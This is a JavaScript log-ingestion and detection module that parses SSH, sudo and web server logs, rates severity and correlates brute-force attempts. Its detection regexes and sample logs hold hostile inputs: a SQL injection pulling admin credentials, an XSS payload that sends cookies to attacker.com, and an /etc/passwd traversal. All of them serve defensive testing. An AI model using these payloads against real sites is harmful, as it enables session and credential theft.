const crypto = require('crypto');

function parseRawLogs(rawText, defaultHost = 'server-01', defaultSource = 'Log Ingestion') {
  if (!rawText || typeof rawText !== 'string') return [];
  const lines = rawText.split(/\r?\n/).map(l => l.trim()).filter(Boolean);
  const events = [];

  for (const line of lines) {
    // 1. Try parsing JSON format
    if (line.startsWith('{') && line.endsWith('}')) {
      try {
        const obj = JSON.parse(line);
        const ip = obj.ip || obj.src_ip || obj.sourceIPAddress || obj.client_ip || obj.source_ip || '127.0.0.1';
        const host = obj.host || obj.hostname || obj.instanceId || defaultHost;
        const user = obj.user || obj.username || obj.userName || obj.actor || '-';
        const msg = obj.message || obj.msg || obj.eventName || obj.summary || line.substring(0, 200);
        const ts = obj.timestamp || obj.eventTime || obj.time || new Date().toISOString();
        let sev = obj.severity || obj.sev || 'Low';
        let type = obj.type || obj.eventType || 'Application Event';

        // Evaluate severity/type if unspecified
        const lower = line.toLowerCase();
        if (lower.includes('error') || lower.includes('denied') || lower.includes('failed') || lower.includes('block')) {
          sev = 'Medium';
        }
        if (lower.includes('root') || lower.includes('admin') || lower.includes('unauthorized') || lower.includes('injection')) {
          sev = 'High';
        }
        if (lower.includes('exploit') || lower.includes('c2') || lower.includes('malware') || lower.includes('exfiltration')) {
          sev = 'Critical';
        }

        events.push({
          type,
          sev,
          src: obj.source || obj.eventSource || 'JSON Log Stream',
          ip,
          host,
          user,
          msg,
          ts,
          metadata: { raw: line, parsed: obj }
        });
        continue;
      } catch (err) {
        // Not JSON, continue to regex parsers
      }
    }

    // 2. Syslog / Linux Auth Log (/var/log/auth.log or /var/log/secure)
    // Example: Oct 31 16:10:02 web-prod-01 sshd[14221]: Failed password for invalid user admin from 194.26.29.112 port 43922 ssh2
    const sshFailMatch = line.match(/(?:([A-Za-z]{3}\s+\d+\s+[\d:]+)\s+)?([^\s:]+)?\s*sshd\[\d+\]:\s*Failed password for (?:invalid user\s+)?(\S+)\s+from\s+(\d+\.\d+\.\d+\.\d+)\s+port\s+(\d+)/i);
    if (sshFailMatch) {
      const [, tsStr, host, user, ip, port] = sshFailMatch;
      events.push({
        type: 'Failed login',
        sev: 'Medium',
        src: 'SSH Auth (/var/log/auth.log)',
        ip,
        host: host || defaultHost,
        user: user || 'root',
        msg: `Failed SSH authentication for ${user} from ${ip}:${port}`,
        ts: tsStr ? new Date(`${tsStr} ${new Date().getFullYear()}`).toISOString() : new Date().toISOString(),
        metadata: { raw: line, protocol: 'SSH2', port: parseInt(port, 10) }
      });
      continue;
    }

    // SSH Success
    const sshSuccessMatch = line.match(/(?:([A-Za-z]{3}\s+\d+\s+[\d:]+)\s+)?([^\s:]+)?\s*sshd\[\d+\]:\s*Accepted\s+(?:password|publickey)\s+for\s+(\S+)\s+from\s+(\d+\.\d+\.\d+\.\d+)\s+port\s+(\d+)/i);
    if (sshSuccessMatch) {
      const [, tsStr, host, user, ip, port] = sshSuccessMatch;
      events.push({
        type: 'Login success',
        sev: 'Low',
        src: 'SSH Auth (/var/log/auth.log)',
        ip,
        host: host || defaultHost,
        user: user || 'svc-deploy',
        msg: `Accepted SSH login for ${user} from ${ip}:${port}`,
        ts: tsStr ? new Date(`${tsStr} ${new Date().getFullYear()}`).toISOString() : new Date().toISOString(),
        metadata: { raw: line, protocol: 'SSH2', port: parseInt(port, 10) }
      });
      continue;
    }

    // Sudo Privilege Escalation
    const sudoMatch = line.match(/(?:([A-Za-z]{3}\s+\d+\s+[\d:]+)\s+)?([^\s:]+)?\s*sudo:\s*(\S+)\s*:\s*TTY=[^;]*;\s*PWD=[^;]*;\s*USER=(\S+)\s*;\s*COMMAND=(.*)/i);
    if (sudoMatch) {
      const [, tsStr, host, caller, targetUser, command] = sudoMatch;
      const isHighSev = targetUser.toLowerCase() === 'root' || command.includes('/bin/bash') || command.includes('/bin/sh') || command.includes('chmod');
      events.push({
        type: 'Privilege escalation',
        sev: isHighSev ? 'Critical' : 'High',
        src: 'Linux Sudo Audit',
        ip: '127.0.0.1',
        host: host || defaultHost,
        user: caller,
        msg: `User '${caller}' elevated privileges to '${targetUser}' executing: ${command.trim()}`,
        ts: tsStr ? new Date(`${tsStr} ${new Date().getFullYear()}`).toISOString() : new Date().toISOString(),
        metadata: { raw: line, caller, targetUser, command: command.trim() }
      });
      continue;
    }

    // 3. Web Access Logs (Nginx / Apache Combined / Common Log Format)
    // Example: 198.51.100.75 - - [31/Oct/2026:16:14:02 +0000] "GET /api/v1/users?id=1%20UNION... HTTP/1.1" 500 241 "-" "sqlmap/1.6.4"
    const webMatch = line.match(/^(\d+\.\d+\.\d+\.\d+)\s+\S+\s+(\S+)\s+\[([^\]]+)\]\s+"([A-Z]+)\s+([^\s"]+)(?:\s+HTTP\/[\d.]+)"\s+(\d{3})\s+(\d+|-)(?:\s+"([^"]*)"\s+"([^"]*)")?/i);
    if (webMatch) {
      const [, ip, rawUser, tsStr, method, uri, statusCode, bytes, referer, userAgent] = webMatch;
      const decodedUri = decodeURIComponent(uri.replace(/\+/g, ' '));
      const user = rawUser !== '-' ? rawUser : '-';

      let sev = 'Low';
      let type = 'HTTP Request';
      let msg = `${method} ${uri} (${statusCode})`;

      // SQL Injection Detection
      const sqliPattern = /(UNION\s+SELECT|'(\s*OR\s*|\s*AND\s*)'1'='1|--|INFORMATION_SCHEMA|SLEEP\s*\(|BENCHMARK\s*\(|DROP\s+TABLE|INSERT\s+INTO)/i;
      // XSS Detection
      const xssPattern = /(<script|%3Cscript|javascript:|onerror=|onload=|alert\s*\(|document\.cookie)/i;
      // Path Traversal Detection
      const traversalPattern = /(\.\.[\/\\]|\/etc\/passwd|\/etc\/shadow|win\.ini|boot\.ini)/i;
      // Recon / Scanner Detection
      const scannerPattern = /(sqlmap|nikto|nmap|masscan|dirbuster|acunetix|gobuster)/i;

      if (sqliPattern.test(decodedUri) || sqliPattern.test(uri)) {
        type = 'SQL injection attempt';
        sev = 'Critical';
        msg = `SQL Injection signature detected in ${method} URI: ${decodedUri.substring(0, 100)}`;
      } else if (traversalPattern.test(decodedUri) || traversalPattern.test(uri)) {
        type = 'Directory traversal';
        sev = 'High';
        msg = `Path traversal signature detected in ${method} URI: ${decodedUri.substring(0, 100)}`;
      } else if (xssPattern.test(decodedUri) || xssPattern.test(uri)) {
        type = 'Cross-site scripting (XSS)';
        sev = 'High';
        msg = `XSS payload detected in ${method} URI: ${decodedUri.substring(0, 100)}`;
      } else if (userAgent && scannerPattern.test(userAgent)) {
        type = 'Network probe';
        sev = 'Medium';
        msg = `Automated vulnerability scanner identified: ${userAgent}`;
      } else if (parseInt(statusCode, 10) >= 500) {
        type = 'Application error';
        sev = 'Medium';
        msg = `Server HTTP ${statusCode} Internal Error for ${method} ${uri}`;
      } else if (parseInt(statusCode, 10) === 401 || parseInt(statusCode, 10) === 403) {
        type = 'Policy drift';
        sev = 'Low';
        msg = `Access Denied (${statusCode}) on ${uri}`;
      }

      events.push({
        type,
        sev,
        src: 'Web Server (Nginx/Apache)',
        ip,
        host: defaultHost,
        user,
        msg,
        ts: tsStr ? new Date(tsStr.replace(':', ' ')).toISOString() : new Date().toISOString(),
        metadata: { raw: line, method, uri, statusCode: parseInt(statusCode, 10), userAgent }
      });
      continue;
    }

    // 4. Generic Fallback Parser (e.g. any log with an IP address)
    const ipMatch = line.match(/\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b/);
    const ip = ipMatch ? ipMatch[1] : '127.0.0.1';
    let sev = 'Low';
    let type = 'Security Log';
    const lower = line.toLowerCase();

    if (lower.includes('critical') || lower.includes('exploit') || lower.includes('malware') || lower.includes('breach')) {
      sev = 'Critical';
      type = 'Malicious Activity';
    } else if (lower.includes('warning') || lower.includes('unauthorized') || lower.includes('denied') || lower.includes('violation')) {
      sev = 'High';
      type = 'Policy Violation';
    } else if (lower.includes('failed') || lower.includes('invalid') || lower.includes('probe') || lower.includes('scan')) {
      sev = 'Medium';
      type = 'Suspicious Login';
    }

    events.push({
      type,
      sev,
      src: defaultSource,
      ip,
      host: defaultHost,
      user: '-',
      msg: line.substring(0, 200),
      ts: new Date().toISOString(),
      metadata: { raw: line }
    });
  }

  // 5. Correlation & Brute-Force Aggregation
  // If 4+ failed logins occur from the same IP within the batch, elevate them or insert a Brute Force event!
  const failedIps = {};
  for (const ev of events) {
    if (ev.type === 'Failed login') {
      failedIps[ev.ip] = (failedIps[ev.ip] || 0) + 1;
    }
  }

  for (const [ip, count] of Object.entries(failedIps)) {
    if (count >= 3) {
      events.unshift({
        type: 'Brute force login',
        sev: count >= 5 ? 'Critical' : 'High',
        src: 'GARAA Correlation Engine',
        ip,
        host: defaultHost,
        user: 'Multiple',
        msg: `Correlated ${count} consecutive failed login attempts originating from source IP ${ip}`,
        ts: new Date().toISOString(),
        metadata: { correlatedCount: count, rootIp: ip }
      });
    }
  }

  return events;
}

// Test sample
const sampleAuthLog = `
Oct 31 16:10:02 web-prod-01 sshd[14221]: Failed password for invalid user admin from 194.26.29.112 port 43922 ssh2
Oct 31 16:10:05 web-prod-01 sshd[14225]: Failed password for root from 194.26.29.112 port 43930 ssh2
Oct 31 16:10:09 web-prod-01 sshd[14230]: Failed password for root from 194.26.29.112 port 43938 ssh2
Oct 31 16:10:14 web-prod-01 sshd[14235]: Failed password for root from 194.26.29.112 port 43946 ssh2
Oct 31 16:10:19 web-prod-01 sshd[14240]: Failed password for root from 194.26.29.112 port 43954 ssh2
Oct 31 16:12:44 web-prod-01 sudo: svc-deploy : TTY=pts/1 ; PWD=/home/svc-deploy ; USER=root ; COMMAND=/bin/bash
`;

const sampleNginxLog = `
198.51.100.75 - - [31/Oct/2026:16:14:02 +0000] "GET /api/v1/users?id=1%20UNION%20SELECT%20null,password,token%20FROM%20admin_credentials-- HTTP/1.1" 500 241 "-" "sqlmap/1.6.4#stable"
198.51.100.75 - - [31/Oct/2026:16:14:15 +0000] "GET /search?q=%3Cscript%3Efetch('http://attacker.com/steal?cookie='+document.cookie)%3C/script%3E HTTP/1.1" 200 4821 "-" "Mozilla/5.0"
198.51.100.75 - - [31/Oct/2026:16:14:30 +0000] "GET /../../../../etc/passwd HTTP/1.1" 403 162 "-" "curl/7.68.0"
203.0.113.19 - - [31/Oct/2026:16:15:00 +0000] "GET /products HTTP/1.1" 200 1204 "https://garaa.in/" "Mozilla/5.0 Chrome/120"
`;

const parsedAuth = parseRawLogs(sampleAuthLog, 'web-prod-01');
const parsedNginx = parseRawLogs(sampleNginxLog, 'web-prod-01');

console.log('Parsed Auth events count:', parsedAuth.length);
console.log('Sample parsed Auth:', parsedAuth[0]); // should be correlated brute force!
console.log('Parsed Nginx events count:', parsedNginx.length);
console.log('Sample parsed Nginx:', parsedNginx.map(x => ({ type: x.type, sev: x.sev, ip: x.ip, msg: x.msg })));
